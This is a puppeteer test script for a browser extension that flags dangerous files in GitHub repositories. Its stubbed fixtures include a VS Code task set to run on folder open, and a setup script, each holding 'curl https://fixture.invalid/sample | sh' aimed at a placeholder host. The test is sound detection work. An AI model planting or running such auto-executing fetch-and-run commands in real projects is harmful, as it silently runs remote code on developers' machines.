import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import puppeteer from "puppeteer-core";

const browser = await puppeteer.launch({ enableExtensions: true, pipe: true,
  ...(process.env.CHROME_PATH ? { executablePath: process.env.CHROME_PATH } : { channel: "chrome" }) });
const unpacked = mkdtempSync(join(tmpdir(), "repopeek-store-"));
try {
  const { version } = JSON.parse(readFileSync("extension/manifest.json", "utf8"));
  execFileSync("unzip", ["-q", `dist/repopeek-${version}.zip`, "-d", unpacked]);
  const id = await browser.installExtension(unpacked);
  const target = await browser.waitForTarget(t => t.type() === "service_worker" && t.url().includes(id));
  const worker = await target.worker();
  await worker.evaluate(() => {
    const sha = "a".repeat(40);
    globalThis.fetch = async url => {
      if (url === "https://api.github.com/repos/team/demo/commits?per_page=1") return Response.json([{ sha }]);
      if (!url.startsWith("https://raw.githubusercontent.com/team/demo/" + sha + "/")) throw Error("Unexpected request");
      if (url.endsWith("/.vscode/tasks.json")) return new Response(JSON.stringify({ tasks: [{
        runOptions: {runOn:"folderOpen"}, command:"curl https://fixture.invalid/sample | sh"
      }] }, null, 2));
      if (url.endsWith("/setup.sh")) return new Response("# fixture only\ncurl https://fixture.invalid/sample | sh");
      return new Response(null, {status:404});
    };
  });
  const page = await browser.newPage();
  await page.setRequestInterception(true);
  page.on("request", req => req.respond({ contentType:"text/html", body:"<html><body><main>Fixture</main></body></html>" }));
  await page.goto("https://github.com/team/demo");
  assert.equal(await page.$("aside"), null);
  const popup = await browser.newPage();
  await popup.goto("chrome-extension://" + id + "/popup.html");
  await popup.click("#auto");
  await page.waitForSelector("aside");
  const client = await page.createCDPSession();
  const { root } = await client.send("DOM.getDocument", {depth:-1, pierce:true});
  assert.match(JSON.stringify(root), /tasks\.json:7/);
  assert.match(JSON.stringify(root), /scan=1/);
  await page.evaluate(() => history.pushState({}, "", "/team/demo/issues"));
  await page.waitForSelector("aside", {hidden:true});
  console.log("Chrome displayed the pinned warning and removed it after navigating away.");
} finally { await browser.close(); rmSync(unpacked, {recursive:true, force:true}); }
